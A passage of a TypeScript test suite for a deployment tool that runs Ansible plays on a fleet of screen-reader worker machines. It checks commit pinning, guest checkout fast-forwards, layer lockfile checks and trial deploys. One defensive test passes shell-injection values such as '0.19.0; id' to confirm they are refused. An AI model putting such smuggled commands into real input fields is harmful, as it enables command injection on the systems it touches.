    assert.equal(unit, `a11y-fleet-${chosen.replace(/\.yml$/, "")}`);
    assert.deepEqual(calls.map((call) => call.split(" ")[0]), ["pin", "ssh"], "the pin is read, then the control plane is asked");
  }
});

test("A11-993: --apply reaches the display play as its own variable, and without it the play only reads", () => {
  const pin = "7e751f5682c1ad35280e24ca424bab3023fc3a40";
  assert.match(startUnitObserved({ chosen: "display-power.yml", pin, apply: true }).command, /ansible-playbook display-power\.yml .*-e a11y_display_apply=true( |$)/);
  assert.doesNotMatch(startUnitObserved({ chosen: "display-power.yml", pin }).command, /a11y_display_apply/);
});

test("A11-948: the deploy command sends the pin and no ref name, so no control branch (or detached `HEAD`) reaches a guest", () => {
  const pin = "7e751f5682c1ad35280e24ca424bab3023fc3a40";
  const { command } = startUnitObserved({ chosen: "deploy.yml", pin });
  assert.match(command, new RegExp(`ansible-playbook deploy\\.yml .*-e a11y_expected_commit=${pin}( |$)`));
  assert.doesNotMatch(command, /a11y_git_ref/);
});

test("#5515: a DIFFERENT pin gives a different command (positive control: the pin is what reaches the guests, not a constant or control's sha)", () => {
  const other = "0123456789abcdef0123456789abcdef01234567";
  assert.match(startUnitObserved({ chosen: "provision-role.yml", pin: other }).command, new RegExp(`a11y_expected_commit=${other}`));
});

/**
 * The environment of every `ansible-playbook` this file starts: its remote temporary folder inside the test's own `dir`. Ansible's default is `~/.ansible/tmp` of the
 * account, which neither `HOME` nor `ANSIBLE_HOME` moves, and a sandbox with a read-only home (atomaut's break-check) refuses it (A11-1248).
 */
const playEnv = (dir: string, env: NodeJS.ProcessEnv): NodeJS.ProcessEnv => ({ ...env, ANSIBLE_REMOTE_TMP: join(dir, ".ansible", "tmp") });

test("A11-1248: a play started here keeps its remote temporary files inside the test's own folder", { skip: spawnSync("ansible-playbook", ["--version"]).status === 0 ? false : "ansible-playbook is not installed on this machine" }, () => {
  const dir = mkdtempSync(join(tmpdir(), "remote-tmp-"));
  try {
    const msg = "{{ lookup('ansible.builtin.config', 'remote_tmp', plugin_type='shell', plugin_name='sh') }}";
    writeFileSync(join(dir, "play.json"), JSON.stringify([{ hosts: "localhost", gather_facts: false, connection: "local", tasks: [{ "ansible.builtin.debug": { msg } }] }]));
    const ran = spawnSync("ansible-playbook", ["-i", "localhost,", join(dir, "play.json")], { encoding: "utf8", cwd: dir, env: playEnv(dir, { ...process.env, ANSIBLE_CONFIG: "", ANSIBLE_NOCOLOR: "1" }) });
    assert.equal(ran.status, 0, `${ran.stdout}\n${ran.stderr}`);
    assert.ok(ran.stdout.includes(`"msg": "${join(dir, ".ansible", "tmp")}"`), ran.stdout);
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

/** The play's own tasks, by name, parsed with PyYAML (this package takes no npm dependency, ADR 0012). `provision.yml` keeps its fast-forward under `tasks:`, `provision-role.yml` under `pre_tasks:`. */
function playTasks(names: string[], file = "provision-role.yml"): Record<string, unknown>[] {
  const script = "import sys,json,yaml\nplay=yaml.safe_load(open(sys.argv[1]))[0]\n"
    + "print(json.dumps([t for t in (play.get('pre_tasks') or []) + (play.get('tasks') or []) if t.get('name') in sys.argv[2:]]))";
  const out = execFileSync("python3", ["-I", "-c", script, fileURLToPath(new URL(`../ansible/${file}`, import.meta.url)), ...names],
    { encoding: "utf8" });
  return JSON.parse(out) as Record<string, unknown>[];
}

const HAVE_PROVISION_TOOLS = ["ansible-playbook", "pwsh"].every((tool) => spawnSync(tool, ["--version"], { encoding: "utf8" }).status === 0);
const NO_PROVISION_TOOLS = "ansible-playbook or pwsh is not installed on this machine, so the play's guest script cannot be run (the control plane has both)";
const FAST_FORWARD = "Fast-forward the guest checkout so the role acts on THIS version";
const LANDED = "The guest is ON the commit it was told to be on";
// The two plays that fast-forward a guest's core checkout, and the task names each one asserts under (#5515 is the second).
const ROLE_PLAY = { file: "provision-role.yml", fastForward: FAST_FORWARD, landed: LANDED };
const MANUAL_PLAY = { file: "provision.yml", fastForward: "Fast-forward the guest checkout so provisioning runs THIS version", landed: LANDED };

/**
 * Runs the REAL fast-forward script and the REAL assertion out of the play against a throwaway guest: only the module
 * is swapped (`win_shell` -> `shell` under `pwsh`, because this machine is not Windows) and nothing else of either task is touched.
 * The core is a local repository of two commits; the guest is a clone of it parked on the first, or on a commit of its own.
 */
function provisionGuest({ guestAt, expect, extra = {}, play = ROLE_PLAY }: { guestAt: "behind" | "diverged"; expect?: "first" | "second"; extra?: Record<string, string>;
  play?: typeof ROLE_PLAY; }): { status: number | null; out: string; head: string; first: string; second: string; } {
  const dir = mkdtempSync(join(tmpdir(), "provision-role-"));
  const git = (cwd: string, ...args: string[]) => execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false", ...args],
    { cwd, encoding: "utf8", env: sandboxGitEnv({ GIT_CONFIG_GLOBAL: "/dev/null" }) }).trim();
  const core = join(dir, "core");
  const guest = join(dir, "guest");
  git(dir, "init", "-q", "-b", "main", core);
  git(core, "commit", "-q", "--allow-empty", "-m", "first");
  const first = git(core, "rev-parse", "HEAD");
  git(dir, "clone", "-q", core, guest);
  git(core, "commit", "-q", "--allow-empty", "-m", "second");
  const second = git(core, "rev-parse", "HEAD");
  if (guestAt === "diverged") git(guest, "commit", "-q", "--allow-empty", "-m", "committed on the guest");
  const [fastForward, landed] = [play.fastForward, play.landed].map((name) => playTasks([name], play.file)[0]!);
  const shellTask: Record<string, unknown> = { ...fastForward, "ansible.builtin.shell": fastForward["ansible.windows.win_shell"], args: { ...(fastForward.args as object), executable: "pwsh" } };
  delete shellTask["ansible.windows.win_shell"];
  const playbook = join(dir, "play.json");
  writeFileSync(playbook, JSON.stringify([{ hosts: "all", gather_facts: false, vars: { a11y_repo_path: guest }, tasks: [shellTask, landed] }]));
  const ran = spawnSync("ansible-playbook", ["-i", "localhost,", "-c", "local", playbook, "-e", JSON.stringify({ ...extra, ...(expect ? { a11y_expected_commit: expect === "first" ? first : second } : {}) })],
    { encoding: "utf8", env: playEnv(dir, sandboxGitEnv({ ANSIBLE_CONFIG: "", ANSIBLE_NOCOLOR: "1" })) });
  return { status: ran.status, out: `${ran.stdout}${ran.stderr}`, head: git(guest, "rev-parse", "HEAD"), first, second };
}

test("#5512: the real fast-forward lands the guest on the commit it resolved, and the assertion passes", { skip: HAVE_PROVISION_TOOLS ? false : NO_PROVISION_TOOLS }, () => {
  const ran = provisionGuest({ guestAt: "behind", extra: { a11y_git_ref: "main" } });
  assert.equal(ran.status, 0, ran.out);
  assert.equal(ran.head, ran.second, "the guest moved from the first commit to the core's tip");
  const named = provisionGuest({ guestAt: "behind" });
  assert.equal(named.status, 0, "`origin/main` is the play's own default when no ref is given");
  assert.equal(named.head, named.second);
});

test("#5512: a commit the guest does not hold fails the box and names it -- the 15-of-15 silent success", { skip: HAVE_PROVISION_TOOLS ? false : NO_PROVISION_TOOLS }, () => {
  const control = "aa3db0764634f8ea3d0112ace0f90c4223dabfd4";
  const ran = provisionGuest({ guestAt: "behind", extra: { a11y_expected_commit: control } });
  assert.notEqual(ran.status, 0, ran.out);
  assert.match(ran.out, new RegExp(`${control} is not a commit in this guest's repository`));
  assert.equal(ran.head, ran.first, "and the checkout was left where it was");
});

test("#5512: a guest that cannot fast-forward fails the box instead of reporting the stale HEAD", { skip: HAVE_PROVISION_TOOLS ? false : NO_PROVISION_TOOLS }, () => {
  const ran = provisionGuest({ guestAt: "diverged" });
  assert.notEqual(ran.status, 0, ran.out);
  assert.match(ran.out, /git merge failed with/);
  assert.notEqual(ran.head, ran.second, "the positive control above lands on the tip, so this guest really did not");
});

test("#5512: the assertion fails a guest whose HEAD is not the commit it resolved", { skip: HAVE_PROVISION_TOOLS ? false : NO_PROVISION_TOOLS }, () => {
  // The merge SUCCEEDS here ("already up to date": the first commit is an ancestor of the diverged guest's HEAD) and HEAD is
  // elsewhere, which is exactly what only the assertion can see.
  const ran = provisionGuest({ guestAt: "diverged", expect: "first" });
  assert.notEqual(ran.status, 0, ran.out);
  assert.match(ran.out, /is on [0-9a-f]{40}, not [0-9a-f]{40}/);
});

test("#5512: nothing that acts on the checkout runs before the assertion", () => {
  const play = readFileSync(fileURLToPath(new URL("../ansible/provision-role.yml", import.meta.url)), "utf8");
  const executable = play.split("\n").filter((line) => !line.trimStart().startsWith("#")).join("\n");
  assert.ok(executable.indexOf(LANDED) > executable.indexOf(FAST_FORWARD) && executable.indexOf(LANDED) < executable.indexOf("tasks/layer-checkouts.yml"));
  assert.doesNotMatch(executable, /rev-parse --short/, "a short sha is not comparable to a full one");
});

// ---------------------------------------------------------------------------------------------------------
// #5515: `provision.yml` (the UTM/hand path, not reachable from `fleet:provision`) ran the same unchecked fast-forward
// `provision-role.yml` did under #5512: `fetch`, `merge --ff-only` and `rev-parse` in one shell, exit status of the last.

test("#5515: provision.yml asserts the guest landed on its commit, and that runs before anything acts on the checkout", () => {
  const play = readFileSync(fileURLToPath(new URL("../ansible/provision.yml", import.meta.url)), "utf8");
  const executable = play.split("\n").filter((line) => !line.trimStart().startsWith("#")).join("\n");
  const at = (text: string) => executable.indexOf(text);
  assert.ok(at(MANUAL_PLAY.fastForward) > 0 && at(MANUAL_PLAY.landed) > at(MANUAL_PLAY.fastForward),
    "the assertion must follow the fast-forward it asserts");
  assert.ok(at(MANUAL_PLAY.landed) < at("tasks/layer-checkouts.yml") && at(MANUAL_PLAY.landed) < at("tasks/run-interactive.yml"),
    "nothing that acts on the checkout (the layer checkouts, the provisioning script) runs before the assertion");
  assert.doesNotMatch(executable, /rev-parse --short/, "a short sha is not comparable to a full one");
  assert.match(executable, /\$LASTEXITCODE -ne 0\) \{ throw "git \$what failed/, "each git call is checked, not only the last one");
});

test("#5515: provision.yml's real fast-forward lands the guest on the commit it resolved, and the assertion passes", { skip: HAVE_PROVISION_TOOLS ? false : NO_PROVISION_TOOLS }, () => {
  const ran = provisionGuest({ guestAt: "behind", extra: { a11y_git_ref: "main" }, play: MANUAL_PLAY });
  assert.equal(ran.status, 0, ran.out);
  assert.equal(ran.head, ran.second, "the guest moved from the first commit to the core's tip");
});

test("#5515: provision.yml fails the box that holds no such commit, naming it, and leaves the checkout where it was", { skip: HAVE_PROVISION_TOOLS ? false : NO_PROVISION_TOOLS }, () => {
  const control = "aa3db0764634f8ea3d0112ace0f90c4223dabfd4";
  const ran = provisionGuest({ guestAt: "behind", extra: { a11y_expected_commit: control }, play: MANUAL_PLAY });
  assert.notEqual(ran.status, 0, ran.out);
  assert.match(ran.out, new RegExp(`${control} is not a commit in this guest's repository`));
  assert.equal(ran.head, ran.first, "and the checkout was left where it was");
});

test("#5515: provision.yml fails a guest that cannot fast-forward, instead of reporting its stale HEAD", { skip: HAVE_PROVISION_TOOLS ? false : NO_PROVISION_TOOLS }, () => {
  const ran = provisionGuest({ guestAt: "diverged", play: MANUAL_PLAY });
  assert.notEqual(ran.status, 0, ran.out);
  assert.match(ran.out, /git merge failed with/);
  assert.notEqual(ran.head, ran.second, "the positive control above lands on the tip, so this guest really did not");
});

test("#5515: provision.yml's assertion fails a guest whose HEAD is not the commit it resolved", { skip: HAVE_PROVISION_TOOLS ? false : NO_PROVISION_TOOLS }, () => {
  // As the #5512 test above: the merge succeeds ("already up to date") and HEAD is elsewhere, which only the assertion can see.
  const ran = provisionGuest({ guestAt: "diverged", expect: "first", play: MANUAL_PLAY });
  assert.notEqual(ran.status, 0, ran.out);
  assert.match(ran.out, /is on [0-9a-f]{40}, not [0-9a-f]{40}/);
});

// #5556 / #5155: the plane's installed layers as `moveControlPlane` and the dry read see them. The judgement itself is tested in layer-checkouts.test.ts.
const MANIFEST = manifestOf(readDeployPins());
const WORKER_VERSION = MANIFEST.layers["nvda-worker"].version as string;
const FLEET_VERSION = MANIFEST.layers["screenreader-fleet"].version as string;
const DECLARED = WORKER_VERSION.replaceAll(".", "\\.");
const LAGGING = `nvda-worker 0.13.0 ${WORKER_VERSION}\nscreenreader-fleet ${FLEET_VERSION} ${FLEET_VERSION}\n`;
const IN_STEP = `nvda-worker ${WORKER_VERSION} ${WORKER_VERSION}\nscreenreader-fleet ${FLEET_VERSION} ${FLEET_VERSION}\n`;

test("#5556 installedLayersRefusal asks with a read-only command and prints the notes of a plane behind its own lockfile", () => {
  const behind = "nvda-worker 0.13.0 0.13.0\nscreenreader-fleet 0.10.2 0.10.2\n";
  const asked: string[] = [];
  const said: string[] = [];
  const refusal = installedLayersRefusal({
    ssh: (command, options) => { asked.push(command); assert.equal(options?.capture, true); return behind; },
    say: (line) => said.push(line),
  });
  assert.equal(refusal, null);
  assert.equal(asked.length, 1);
  assert.doesNotMatch(asked[0], /git (merge|checkout|fetch)|pnpm install|\brm\b|>\s*\/(?!dev\/null)/, "it reads and writes nothing");
  assert.equal(said.length, 2);
});

/** The command a checkout step carries to the control machine, or null for any other call. */
function stepOfCheckout(command: string): string | null {
  if (!command.includes("checkout-step.lock")) return null;
  const encoded = command.trim().split(" ").at(-1)!.replaceAll("'", "");
  return (JSON.parse(Buffer.from(encoded, "base64").toString()) as { command: string }).command;
}

/**
 * `moveControlPlane` run for real. Each read of the plane answers from `reads` in turn, so a test can say what the plane shows before and after
 * an install; every other command is recorded and answered empty. Returns what was asked, what was refused, and whether the refusal ended the call.
 */
function moveObserved({ reads }: { reads: string[] }) {
  const asked: string[] = [];
  const refused: string[] = [];
  const refuse = (text: string): never => { refused.push(text); throw new Error("refused"); };
  const ssh = (command: string) => {
    const step = stepOfCheckout(command);
    asked.push(step ?? command);
    if (step !== null) return JSON.stringify({ action: isInstall(step) ? "installed" : "moved", head: "a".repeat(40) });
    return command === installedLayersRead(MANIFEST) ? (reads.shift() ?? "") : "";
  };
  let threw = false;
  try {
    moveControlPlane({ ref: "main", expected: "a".repeat(40), layerCommits: {} }, { ssh, declaredCore: () => "7".repeat(40), say: () => undefined, refuse });
  } catch { threw = true; }
  return { asked, refused, threw };
}
const isMove = (command: string) => command.includes("git merge --ff-only");
const isRead = (command: string) => command === installedLayersRead(MANIFEST);
const isInstall = (command: string) => /^cd \S+ && pnpm install --frozen-lockfile --ignore-scripts --prod$/.test(command);

test("#5155 a lockfile that declares the release, with node_modules behind it, is repaired by ONE frozen install, then moved", () => {
  const { asked, refused, threw } = moveObserved({ reads: [LAGGING, IN_STEP] });
  assert.equal(threw, false, `the repaired plane must reach the move, refused: ${refused.join(" | ")}`);
  assert.deepEqual(asked.map((command) => (isRead(command) ? "read" : isInstall(command) ? "install" : isMove(command) ? "move" : "other")), ["read", "install", "read", "move"]);
  assert.doesNotMatch(asked[1], /no-frozen-lockfile/, "the install is frozen: it lays only what the tracked lockfile names");
});

test("#5155 an install that does not bring the layers into step is still a refusal, and nothing is written", () => {
  const { asked, refused, threw } = moveObserved({ reads: [LAGGING, LAGGING] });
  assert.equal(threw, true);
  assert.equal(refused.length, 1);
  assert.match(refused[0], new RegExp(String.raw`installed 0\.13\.0 .* resolves ${DECLARED}, deploy-pins\.json declares ${DECLARED}`));
  assert.match(refused[0], /^fleet:deploy ran pnpm install --frozen-lockfile --ignore-scripts --prod in \S+ and the layers still disagree\./);
  assert.equal(asked.filter(isInstall).length, 1, "the install is run once, never looped");
  assert.equal(asked.some(isMove), false, "the plane is not written to after a disagreement");
});

test("#5155 an unreadable plane is not repaired: no install is asked, and the first write is refused", () => {
  const { asked, threw } = moveObserved({ reads: ["nvda-worker none none\nscreenreader-fleet none none\n"] });
  assert.equal(threw, true);
  assert.equal(asked.some(isInstall), false);
  assert.equal(asked.some(isMove), false);
});

test("#5155 a plane whose own lockfile is behind is not repaired: no install, and the move proceeds with its note", () => {
  const behind = `nvda-worker 0.13.0 0.13.0\nscreenreader-fleet ${FLEET_VERSION} ${FLEET_VERSION}\n`;
  const { asked, threw } = moveObserved({ reads: [behind] });
  assert.equal(threw, false);
  assert.equal(asked.some(isInstall), false, "an install before the move would lay the OLD lockfile");
  assert.equal(isMove(asked[1]), true);
});

test("#5155 a lag BESIDE a layer behind its own lockfile is NOT installed: refused before any write, with no install asked", () => {
  const mixed = `nvda-worker 0.13.0 ${WORKER_VERSION}\nscreenreader-fleet 0.10.2 0.10.2\n`;
  const { asked, refused, threw } = moveObserved({ reads: [mixed] });
  assert.equal(threw, true);
  assert.equal(asked.some(isInstall), false, "an install would lay the OLD lockfile for the layer that is behind");
  assert.equal(asked.some(isMove), false, "the plane is not written to");
  assert.match(refused[0], /layer nvda-worker .*installed 0\.13\.0/, "the lag is still named");
  assert.match(refused[0], /fleet:deploy does not install for this/, "the remedy is not the install");
});

test("#5155 the dry read says what would be installed and installs nothing", () => {
  const asked: string[] = [];
  const refusal = installedLayersRefusal({ ssh: (command) => { asked.push(command); return LAGGING; }, say: () => undefined });
  assert.match(refusal ?? "", new RegExp(String.raw`the repair is pnpm install --frozen-lockfile --ignore-scripts --prod in \S+, which fleet:deploy runs once`));
  assert.deepEqual(asked.map((command) => (isRead(command) ? "read" : "other")), ["read"], "only the read reached the plane");
});

test("#5556 positive control: with the layers in step the same call reads, THEN writes", () => {
  const { asked, threw } = moveObserved({ reads: [IN_STEP] });
  assert.equal(threw, false);
  assert.equal(asked.length, 2);
  assert.equal(isMove(asked[0]), false, "the first command is the read");
  assert.equal(isMove(asked[1]), true, "the second is the move");
});

test("#5556 an unreadable plane stops the first write too", () => {
  const { asked, threw } = moveObserved({ reads: ["nvda-worker none none\nscreenreader-fleet none none\n"] });
  assert.equal(threw, true);
  assert.equal(asked.some(isMove), false);
});

// ---------------------------------------------------------------------------------------------------------
// A11-673: a trial puts a candidate worker release on one or two named boxes, with deploy-pins.json and the rest of the fleet as they are.

const TRIAL_CORE = "c".repeat(40);
const trialFlags = (over: Partial<Parameters<typeof trialFlagsRefusal>[0]> = {}) => trialFlagsRefusal({
  chosen: "deploy.yml", trial: "nvda-worker@0.19.0", trialCore: TRIAL_CORE, owner: "A11-732", limitFlag: "a11y-worker-6,a11y-worker-13", layerRefs: [], ...over });

test("A11-673: a trial deploy is accepted on one or two named boxes, with its release and its core commit", () => {
  assert.equal(trialFlags(), null);
  assert.equal(trialFlags({ limitFlag: "a11y-worker-6" }), null);
  assert.equal(trialFlagsRefusal({ chosen: "deploy.yml", trial: undefined, trialCore: undefined, limitFlag: undefined, layerRefs: [] }), null, "no trial is not a refusal");
  assert.deepEqual(trialAsked({ trial: "nvda-worker@0.19.0", trialCore: TRIAL_CORE, owner: "A11-732" }), { version: "0.19.0", core: TRIAL_CORE, owner: "A11-732" });
  assert.equal(trialAsked({ trial: undefined, trialCore: undefined }), null);
});

test("A11-732: a trial deploy without --limit is accepted (every ready box), any number of named boxes is accepted, and the group is refused", () => {
  assert.equal(trialFlags({ limitFlag: undefined }), null, "no --limit means every ready box");
  const boxes = (n: number) => Array.from({ length: n }, (_, i) => `a11y-worker-${i + 2}`).join(",");
  assert.equal(trialFlags({ limitFlag: boxes(8) }), null);
  assert.equal(trialFlags({ limitFlag: boxes(16) }), null, "the old cap of eight is gone");
  assert.match(trialFlags({ limitFlag: "a11y_workers" }) ?? "", /leave --limit out for every ready box/);
});

test("A11-732: a trial deploy is refused without an owner, or with one that is not a ticket key", () => {
  assert.match(trialFlags({ owner: undefined }) ?? "", /--owner=: the owner is the ticket key/);
  assert.match(trialFlags({ owner: "not a key" }) ?? "", /--owner=not a key/);
  assert.equal(trialAsked({ trial: "nvda-worker@0.19.0", trialCore: TRIAL_CORE, owner: "A11-732" })?.owner, "A11-732");
});

test("A11-732: a --trial-core that is neither the pin nor a branch tip is refused, with an injected ls-remote", () => {
  const pin = "1".repeat(40);
  const tip = "2".repeat(40);
  const lsRemote = () => `${tip}\trefs/heads/main\n`;
  assert.equal(trialFlags({ trialCore: tip, pin, lsRemote }), null);
  assert.equal(trialFlags({ trialCore: pin, pin, lsRemote }), null);
  assert.match(trialFlags({ trialCore: TRIAL_CORE, pin, lsRemote }) ?? "", /neither the manifest's pin .* nor the tip of a branch/);
});

test("A11-673: a trial is refused on another play, with one flag of the pair, another layer, a short or non-hex core, or --layer-ref", () => {
  assert.match(trialFlags({ chosen: "provision-role.yml" }) ?? "", /only deploy\.yml/);
  assert.match(trialFlags({ trialCore: undefined }) ?? "", /--trial-core without --trial/);
  assert.match(trialFlags({ trial: undefined }) ?? "", /--trial-core without --trial/);
  assert.match(trialFlags({ trial: "screenreader-fleet@0.19.0" }) ?? "", /only the nvda-worker layer/);
  assert.match(trialFlags({ trial: "nvda-worker@0.19" }) ?? "", /exact x\.y\.z/);
  assert.match(trialFlags({ trialCore: "abc1234" }) ?? "", /a full commit/);
  assert.match(trialFlags({ trialCore: "C".repeat(40) }) ?? "", /a full commit/);
  assert.match(trialFlags({ layerRefs: ["nvda-worker=" + "a".repeat(40)] }) ?? "", /--layer-ref/);
});

test("A11-673: the trial's extra vars reach the play, its core commit stands in for the declared one, and a deploy without a trial carries none of it", () => {
  const trial = { package: "@a11ign/screenreader-worker", version: "0.19.0", code: "d1c98aa032198754", core: TRIAL_CORE, owner: "A11-673", leaseId: "fleet-deploy:A11-673:1" };
  const declared = "7e751f5682c1ad35280e24ca424bab3023fc3a40";
  const run = (withTrial: typeof trial | null) => {
    const calls: string[] = [];
    startPlaybookUnit({ chosen: "deploy.yml", limitFlag: "a11y-worker-6,a11y-worker-13", serialFlag: undefined, allowEdgeDowngrade: false, apply: false,
      displayMode: undefined, layerCommits: {}, aim: { addresses: {}, workers: [] }, startedAt: "2026-12-28T00:00:00.000Z", trial: withTrial },
    { ssh: (command) => { calls.push(command); return command.includes("deploy-lease.ts take") ? '{"taken":true}' : ""; }, declaredCore: () => declared });
    return calls.find((call) => call.includes("ansible-playbook")) ?? "";
  };
  const trialed = run(trial);
  assert.match(trialed, /-e a11y_trial_version=0\.19\.0 -e a11y_trial_code=d1c98aa032198754/);
  assert.match(trialed, new RegExp(`-e a11y_expected_commit=${TRIAL_CORE}( |$)`), "the guests land on the trial's core commit");
  assert.equal(trialed.includes(declared), false, "and never the declared one");
  assert.match(trialed, / -l a11y-worker-6,a11y-worker-13/);
  const plain = run(null);
  assert.equal(plain.includes("a11y_trial"), false);
  assert.match(plain, new RegExp(`-e a11y_expected_commit=${declared}( |$)`));
});

test("A11-673: a trial's version and code may not carry anything a shell reads", () => {
  assert.equal(trialExtraVars(null), "");
  assert.throws(() => trialExtraVars({ version: "0.19.0; id", code: "abc" }), /may reach a shell/);
  assert.throws(() => trialExtraVars({ version: "0.19.0", code: "abc; id" }), /may reach a shell/);
});

/**
 * The trial tasks of the REAL deploy.yml, run by the real `ansible-playbook` on localhost (A11-673). The play's pre-tasks are lifted by name, in order, into a
 * play of their own with `deploy-pins.json` beside it; the one task that asks this checkout for the pinned release's code is given a stand-in command (it needs
 * the plane's node_modules) and keeps its `when`, `register` and `delegate_to`. What the play settled on is written to a file and read back.
 */
function deployFactsFor(extra: Record<string, string>): { code: string; versions: Record<string, string>; pinnedCodeRan: boolean } {
  const dir = mkdtempSync(join(tmpdir(), "deploy-trial-"));
  try {
    const here = dirname(fileURLToPath(import.meta.url));
    mkdirSync(join(dir, "ansible"));
    writeFileSync(join(dir, "ansible.cfg"), "[defaults]\n");
    copyFileSync(join(here, "..", "deploy-pins.json"), join(dir, "deploy-pins.json"));
    const lifted = spawnSync("python3", ["-I", "-c", `
import json, sys, yaml
play = yaml.safe_load(open(sys.argv[1]))[0]
names = ["Work out the code version this checkout expects", "A trial is judged against the candidate's code",
         "Which release deploy-pins.json names for each layer", "A trial changes the worker release a box is judged against, and nothing else"]
tasks = {t["name"]: t for t in play.get("pre_tasks", []) + play.get("tasks", [])}
missing = [n for n in names if n not in tasks]
if missing: sys.exit("tasks not in deploy.yml: " + ", ".join(missing))
picked = [tasks[n] for n in names]
stand_in = picked[0]
del stand_in["ansible.builtin.command"]
stand_in["ansible.builtin.shell"] = "echo ran > " + sys.argv[4] + "; echo pinnedcode"
stand_in.pop("args", None)
picked.append({"name": "write what the play settled on", "delegate_to": "localhost", "ansible.builtin.copy": {"dest": sys.argv[2], "content":
  "{{ {'code': expected_code.stdout, 'versions': {'nvda-worker': a11y_layer_pins['nvda-worker'].version, 'screenreader-fleet': a11y_layer_pins['screenreader-fleet'].version}} | to_json }}"}})
json.dump([{"hosts": "localhost", "gather_facts": False, "connection": "local", "tasks": picked}], open(sys.argv[3], "w"))
`, join(here, "..", "ansible", "deploy.yml"), join(dir, "out.json"), join(dir, "ansible", "lifted.yml"), join(dir, "pinned-code-ran")], { encoding: "utf8" });
    assert.equal(lifted.status, 0, lifted.stderr);
    const varArgs = Object.entries(extra).flatMap(([name, value]) => ["-e", `${name}=${value}`]);
    const ran = spawnSync("ansible-playbook", ["-i", "localhost,", join(dir, "ansible", "lifted.yml"), ...varArgs], { encoding: "utf8", cwd: dir,
      env: playEnv(dir, { ...process.env, ANSIBLE_LOCALHOST_WARNING: "False", ANSIBLE_INVENTORY_UNPARSED_WARNING: "False", ANSIBLE_HOME: join(dir, ".ansible"), ANSIBLE_CONFIG: join(dir, "ansible.cfg") }) });
    assert.equal(ran.status, 0, `${ran.stdout}\n${ran.stderr}`);
    return { ...JSON.parse(readFileSync(join(dir, "out.json"), "utf8")), pinnedCodeRan: existsSync(join(dir, "pinned-code-ran")) };
  } finally { rmSync(dir, { recursive: true, force: true }); }
}

/**
 * The REAL play headers of deploy.yml (hosts and `any_errors_fatal`, exactly as written there), run by the real `ansible-playbook` over three local hosts (A11-699).
 * The body is replaced: a `fail` on host `b`, then a sleep on every host. Returns the recap per host and the wall time in ms.
 */
function runDeployHeaders({ trial, limit }: { trial: boolean; limit: string }): { recap: Record<string, { ok: number; failed: number; skipped: number }>; ms: number } {
  const dir = mkdtempSync(join(tmpdir(), "deploy-headers-"));
  try {
    const here = dirname(fileURLToPath(import.meta.url));
    writeFileSync(join(dir, "ansible.cfg"), "[defaults]\nforks = 20\n");
    writeFileSync(join(dir, "inventory"), "[a11y_workers]\na\nb\nc\n");
    const lifted = spawnSync("python3", ["-I", "-c", `
import json, sys, yaml
plays = yaml.safe_load(open(sys.argv[1]))
body = [{"name": "one box fails", "ansible.builtin.fail": {"msg": "b is busy"}, "when": "inventory_hostname == 'b'"},
        {"name": "the rest of the deploy", "ansible.builtin.command": "sleep 4"}]
out = []
for play in plays:
    header = {k: v for k, v in play.items() if k not in ("pre_tasks", "tasks", "post_tasks", "vars")}
    header.update({"gather_facts": False, "connection": "local", "tasks": body})
    out.append(header)
json.dump(out, open(sys.argv[2], "w"))
`, join(here, "..", "ansible", "deploy.yml"), join(dir, "lifted.yml")], { encoding: "utf8" });
    assert.equal(lifted.status, 0, lifted.stderr);
    const started = Date.now();
    const ran = spawnSync("ansible-playbook", ["-i", join(dir, "inventory"), join(dir, "lifted.yml"), "-l", limit, ...(trial ? ["-e", "a11y_trial_version=9.8.7"] : [])], { encoding: "utf8", cwd: dir,
      env: playEnv(dir, { ...process.env, ANSIBLE_HOME: join(dir, ".ansible"), ANSIBLE_CONFIG: join(dir, "ansible.cfg"), ANSIBLE_INTERPRETER_PYTHON_FALLBACK: "auto_silent", ANSIBLE_DEPRECATION_WARNINGS: "False" }) });
    const ms = Date.now() - started;
    const recap: Record<string, { ok: number; failed: number; skipped: number }> = {};
    for (const m of ran.stdout.matchAll(/^(\S+)\s*: ok=(\d+)\s.*?failed=(\d+)\s+skipped=(\d+)/gm)) recap[m[1]!] = { ok: Number(m[2]), failed: Number(m[3]), skipped: Number(m[4]) };
    return { recap, ms };
  } finally { rmSync(dir, { recursive: true, force: true }); }
}

test("A11-699: a trial deploy runs the boxes side by side and drops the one that fails, while a deploy without a trial still stops for every box", { skip: HAVE_PROVISION_TOOLS ? false : NO_PROVISION_TOOLS }, () => {
  const one = runDeployHeaders({ trial: true, limit: "a" });
  assert.equal(one.recap["a"]?.ok, 1, "one box alone ran the sleep");
  const trial = runDeployHeaders({ trial: true, limit: "a,b,c" });
  assert.equal(trial.recap["b"]?.failed, 1, "the busy box is dropped");
  assert.equal(trial.recap["a"]?.ok, 1, "box a finished the deploy");
  assert.equal(trial.recap["c"]?.ok, 1, "box c finished the deploy");
  assert.ok(trial.ms < 2 * one.ms, `three boxes took ${trial.ms} ms against ${one.ms} ms for one: they ran side by side`);
  const plain = runDeployHeaders({ trial: false, limit: "a,b,c" });
  assert.equal(plain.recap["b"]?.failed, 1);
  assert.equal(plain.recap["a"]?.ok, 0, "without a trial one box's failure stops the play for box a");
  assert.equal(plain.recap["c"]?.ok, 0, "and for box c: a manifest deploy never leaves the fleet on two code versions");
});

test("A11-673: deploy.yml, run by ansible-playbook, judges a trial box against the candidate's code and release, and a deploy without a trial against the pins", () => {
  const pins = readDeployPins();
  const plain = deployFactsFor({});
  assert.equal(plain.code, "pinnedcode", "without a trial the code is the pinned release's");
  assert.equal(plain.pinnedCodeRan, true);
  assert.equal(plain.versions["nvda-worker"], pins.layers["nvda-worker"]!.version);
  const trial = deployFactsFor({ a11y_trial_version: "9.8.7", a11y_trial_code: "trialcode0019" });
  assert.equal(trial.code, "trialcode0019", "a trial box is held to the candidate's own code");
  assert.equal(trial.pinnedCodeRan, false, "and the pinned release's code is not asked for");
  assert.equal(trial.versions["nvda-worker"], "9.8.7", "the release asserted after the install is the candidate");
  assert.equal(trial.versions["screenreader-fleet"], pins.layers["screenreader-fleet"]!.version, "no other layer's pin moves");
  assert.notEqual(trial.versions["nvda-worker"], pins.layers["nvda-worker"]!.version);
  const flags = readFileSync(new URL("./fleet-playbook.ts", import.meta.url), "utf8");
  assert.match(flags, /"--trial=", "--trial-core="/, "the flags are known, so the wrapper does not ignore them");
});

test("A11-813: --trial-nvda is a trial's NVDA version, reaches the play as a11y_trial_nvda, and is refused alone or malformed", () => {
  assert.equal(trialFlags({ trialNvda: "2026.3.2" }), null);
